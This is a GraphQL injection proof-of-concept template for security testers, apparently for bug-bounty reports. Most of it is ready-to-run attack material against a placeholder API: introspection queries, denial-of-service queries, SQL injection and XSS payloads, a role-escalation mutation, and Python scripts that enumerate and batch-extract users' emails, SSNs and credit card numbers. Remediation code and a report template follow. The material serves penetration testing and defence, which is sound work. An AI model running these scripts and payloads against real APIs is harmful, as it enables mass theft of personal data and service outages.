# GraphQL Injection PoC Template

## Vulnerability Overview

**Vulnerability Type:** GraphQL Injection & Information Disclosure  
**Severity:** High to Critical  
**CVSS 3.1 Score:** 8.6 (High)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L  
**CWE:** CWE-89 (SQL Injection), CWE-200 (Information Exposure)  

## Description

GraphQL APIs are vulnerable to injection attacks, introspection abuse, batching attacks, and denial of service when proper input validation, query complexity limits, and security controls are missing.

## Common GraphQL Vulnerabilities

### 1. Introspection Exposure

**PoC:**
```graphql
query IntrospectionQuery {
  __schema {
    types {
      name
      kind
      description
      fields {
        name
        type {
          name
          kind
        }
      }
    }
  }
}
```

**Curl Command:**
```bash
curl 'https://api.target.com/graphql' \
  -H 'Content-Type: application/json' \
  --data-binary '{"query":"query IntrospectionQuery { __schema { types { name kind description fields { name type { name kind } } } } }"}'
```

### 2. Field Duplication Attack (DoS)

```graphql
query DuplicateFields {
  user(id: 1) {
    email1: email
    email2: email
    email3: email
    # ... repeat 1000 times
    email1000: email
  }
}
```

### 3. Deeply Nested Queries (DoS)

```graphql
query DeepNesting {
  user(id: 1) {
    posts {
      comments {
        author {
          posts {
            comments {
              author {
                posts {
                  # ... nest 100 levels deep
                }
              }
            }
          }
        }
      }
    }
  }
}
```

### 4. Batch Query Attack

```graphql
query BatchAttack {
  user1: user(id: 1) { email ssn creditCard }
  user2: user(id: 2) { email ssn creditCard }
  user3: user(id: 3) { email ssn creditCard }
  # ... repeat for 10,000 users
  user10000: user(id: 10000) { email ssn creditCard }
}
```

### 5. IDOR via GraphQL

```graphql
query UserIDOR {
  user(id: 12345) {
    id
    email
    ssn
    creditCardNumber
    privateMessages {
      content
      from
      to
    }
  }
}
```

**Enumeration Script:**
```python
import requests
import json

def enumerate_users_graphql(start_id, end_id):
    """Enumerate users via GraphQL IDOR"""
    
    url = "https://api.target.com/graphql"
    headers = {"Content-Type": "application/json"}
    
    for user_id in range(start_id, end_id):
        query = f"""
        query {{
          user(id: {user_id}) {{
            id
            email
            firstName
            lastName
            ssn
          }}
        }}
        """
        
        response = requests.post(
            url,
            headers=headers,
            json={"query": query}
        )
        
        if response.status_code == 200:
            data = response.json()
            if 'data' in data and data['data']['user']:
                print(f"[+] User {user_id}: {data['data']['user']}")
        
        # Rate limiting bypass: small delay
        time.sleep(0.1)

enumerate_users_graphql(1, 10000)
```

### 6. SQL Injection via GraphQL

**Vulnerable Query:**
```graphql
query SearchUsers {
  users(search: "' OR '1'='1") {
    id
    email
  }
}
```

**Union-Based Injection:**
```graphql
query SQLi {
  users(search: "' UNION SELECT null, username, password FROM admin_users--") {
    id
    email
  }
}
```

### 7. Authorization Bypass

```graphql
# Normal query (restricted)
query GetUser {
  user(id: 1) {
    publicProfile {
      name
    }
  }
}

# Bypass via field aliasing
query BypassAuth {
  user(id: 1) {
    publicProfile {
      name
    }
    # Directly access restricted fields
    email
    ssn
    creditCard
  }
}
```

### 8. Mutation Injection

```graphql
mutation UpdateProfile {
  updateUser(id: 1, input: {
    bio: "<script>alert(1)</script>"
    role: "ADMIN"  # Privilege escalation attempt
  }) {
    id
    role
  }
}
```

## Advanced GraphQL Attacks

### 1. Circular Query Fragment Attack

```graphql
query CircularFragment {
  ...A
}

fragment A on Query {
  ...B
}

fragment B on Query {
  ...A
}
```

### 2. Alias-Based Batching for IDOR

```python
def generate_batch_idor_query(ids):
    """Generate batched GraphQL IDOR query"""
    
    query_parts = []
    for i, user_id in enumerate(ids):
        alias = f"user{i}"
        query_parts.append(f"""
        {alias}: user(id: {user_id}) {{
          id
          email
          ssn
          creditCard
        }}
        """)
    
    query = "query BatchIDOR {" + "\n".join(query_parts) + "}"
    return query

# Generate query for 1000 users
ids = range(1, 1001)
batch_query = generate_batch_idor_query(ids)

# Execute
response = requests.post(
    'https://api.target.com/graphql',
    json={'query': batch_query}
)

print(f"Extracted data for {len(response.json()['data'])} users")
```

### 3. Directive Abuse

```graphql
query DirectiveAbuse {
  user(id: 1) @skip(if: false) {
    email @include(if: true)
    ssn @include(if: true)
    adminPanel @include(if: true)
  }
}
```

### 4. Subscription Abuse

```graphql
subscription SpamMessages {
  messageAdded {
    id
    content
    author {
      email
      password  # Attempt to leak sensitive data
    }
  }
}
```

## Comprehensive GraphQL Recon

```python
import requests
import json

class GraphQLRecon:
    def __init__(self, endpoint):
        self.endpoint = endpoint
        self.schema = None
    
    def introspect(self):
        """Full introspection query"""
        query = """
        query IntrospectionQuery {
          __schema {
            queryType { name }
            mutationType { name }
            subscriptionType { name }
            types {
              ...FullType
            }
            directives {
              name
              description
              locations
              args {
                ...InputValue
              }
            }
          }
        }

        fragment FullType on __Type {
          kind
          name
          description
          fields(includeDeprecated: true) {
            name
            description
            args {
              ...InputValue
            }
            type {
              ...TypeRef
            }
          }
          inputFields {
            ...InputValue
          }
          interfaces {
            ...TypeRef
          }
          enumValues(includeDeprecated: true) {
            name
            description
          }
          possibleTypes {
            ...TypeRef
          }
        }

        fragment InputValue on __InputValue {
          name
          description
          type { ...TypeRef }
          defaultValue
        }

        fragment TypeRef on __Type {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
                ofType {
                  kind
                  name
                }
              }
            }
          }
        }
        """
        
        response = requests.post(
            self.endpoint,
            json={'query': query}
        )
        
        if response.status_code == 200:
            self.schema = response.json()
            return self.schema
        else:
            print(f"[!] Introspection failed: {response.status_code}")
            return None
    
    def find_sensitive_fields(self):
        """Identify potentially sensitive fields"""
        if not self.schema:
            self.introspect()
        
        sensitive_keywords = [
            'password', 'ssn', 'credit', 'card', 'secret',
            'token', 'api_key', 'private', 'admin'
        ]
        
        findings = []
        
        for type_def in self.schema['data']['__schema']['types']:
            if type_def.get('fields'):
                for field in type_def['fields']:
                    field_name = field['name'].lower()
                    if any(kw in field_name for kw in sensitive_keywords):
                        findings.append({
                            'type': type_def['name'],
                            'field': field['name'],
                            'description': field.get('description', '')
                        })
        
        return findings
    
    def test_idor(self, query_name, id_param, test_ids):
        """Test for IDOR in query"""
        results = []
        
        for test_id in test_ids:
            query = f"""
            query {{
              {query_name}({id_param}: {test_id}) {{
                id
                email
              }}
            }}
            """
            
            response = requests.post(
                self.endpoint,
                json={'query': query}
            )
            
            if response.status_code == 200:
                data = response.json()
                if 'data' in data and data['data'][query_name]:
                    results.append({
                        'id': test_id,
                        'data': data['data'][query_name]
                    })
        
        return results

# Use the recon tool
recon = GraphQLRecon('https://api.target.com/graphql')

# Run introspection
schema = recon.introspect()
print(f"[+] Retrieved schema with {len(schema['data']['__schema']['types'])} types")

# Find sensitive fields
sensitive = recon.find_sensitive_fields()
print(f"[!] Found {len(sensitive)} potentially sensitive fields:")
for finding in sensitive:
    print(f"  - {finding['type']}.{finding['field']}")

# Test IDOR
idor_results = recon.test_idor('user', 'id', range(1, 100))
print(f"[!] IDOR test: accessed {len(idor_results)} unauthorized users")
```

## Impact Assessment

**Confidentiality:** High - Information disclosure, data enumeration  
**Integrity:** High - Unauthorized mutations  
**Availability:** High - DoS via complex queries

**Attack Scenarios:**
- Mass data extraction via batching
- IDOR enumeration of all users
- Denial of service via nested queries
- SQL injection in search parameters
- Privilege escalation via mutation abuse

## Remediation

### 1. Disable Introspection in Production

```javascript
// Node.js / Apollo Server
const { ApolloServer } = require('apollo-server');

const server = new ApolloServer({
  typeDefs,
  resolvers,
  introspection: process.env.NODE_ENV !== 'production',
  playground: process.env.NODE_ENV !== 'production'
});
```

### 2. Implement Query Complexity Limits

```javascript
const { createComplexityLimitRule } = require('graphql-validation-complexity');

const server = new ApolloServer({
  typeDefs,
  resolvers,
  validationRules: [
    createComplexityLimitRule(1000, {
      onCost: (cost) => {
        console.log('Query cost:', cost);
      }
    })
  ]
});
```

### 3. Rate Limiting and Depth Limiting

```javascript
const depthLimit = require('graphql-depth-limit');
const { RateLimiterMemory } = require('rate-limiter-flexible');

const rateLimiter = new RateLimiterMemory({
  points: 100, // requests
  duration: 60  // per 60 seconds
});

const server = new ApolloServer({
  typeDefs,
  resolvers,
  validationRules: [depthLimit(5)],  // Max depth 5
  context: async ({ req }) => {
    const ip = req.ip;
    await rateLimiter.consume(ip);  // Throws if limit exceeded
    return { user: req.user };
  }
});
```

### 4. Input Validation and Sanitization

```javascript
const resolvers = {
  Query: {
    user: async (_, { id }, context) => {
      // Validate input
      if (typeof id !== 'number' || id < 1) {
        throw new Error('Invalid ID');
      }
      
      const user = await User.findById(id);
      
      // Authorization check
      if (!canAccessUser(context.user, user)) {
        throw new ForbiddenError('Access denied');
      }
      
      return user;
    }
  },
  Mutation: {
    updateUser: async (_, { id, input }, context) => {
      // Sanitize input
      const sanitized = {
        bio: sanitizeHtml(input.bio),
        name: validator.escape(input.name)
      };
      
      // Prevent privilege escalation
      delete input.role;
      delete input.isAdmin;
      
      return User.update(id, sanitized);
    }
  }
};
```

### 5. Field-Level Authorization

```javascript
const { shield, rule } = require('graphql-shield');

const isOwner = rule()(async (parent, args, context) => {
  return context.user.id === args.id;
});

const isAdmin = rule()(async (parent, args, context) => {
  return context.user.role === 'ADMIN';
});

const permissions = shield({
  Query: {
    user: isOwner || isAdmin
  },
  User: {
    email: isOwner || isAdmin,
    ssn: isAdmin,
    creditCard: isAdmin
  }
});

const server = new ApolloServer({
  typeDefs,
  resolvers,
  middlewares: [permissions]
});
```

## Testing Tools

```bash
# GraphQL Voyager (visualization)
npm install --global @graphql-tools/voyager

# GraphQLmap (penetration testing)
git clone https://github.com/swisskyrepo/GraphQLmap
python graphqlmap.py -u https://api.target.com/graphql

# InQL Scanner (Burp extension)
# Install InQL from BApp Store

# Manual testing with curl
curl 'https://api.target.com/graphql' \
  -H 'Content-Type: application/json' \
  --data '{"query":"{ __schema { types { name } } }"}'
```

## References

- **GraphQL Security:** https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html
- **HackerOne GraphQL:** https://www.hackerone.com/vulnerability-and-security-testing/graphql-testing
- **GraphQL Best Practices:** https://graphql.org/learn/best-practices/

## Report Template

```markdown
**Title:** GraphQL Introspection Enabled + IDOR Allows Mass Data Extraction

**Severity:** Critical (CVSS 8.6)

**Description:**
The GraphQL API has introspection enabled and lacks proper authorization
on user queries, allowing enumeration and extraction of all user data.

**Steps to Reproduce:**
1. Run introspection query to map schema
2. Identify user(id) query with sensitive fields
3. Execute batch query for IDs 1-10000
4. Extract email, SSN, credit card data

**Impact:**
- Complete database enumeration
- PII exposure for all users
- GDPR/PCI-DSS violations

**Proof of Concept:**
```python
# Batch IDOR extraction
query = "query {" + "\n".join([
    f"user{i}: user(id: {i}) {{ email ssn creditCard }}"
    for i in range(1, 10001)
]) + "}"

# Single request extracts 10,000 users
```

**Remediation:**
1. Disable introspection in production
2. Implement field-level authorization
3. Add query complexity limits
4. Rate limit GraphQL endpoint
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
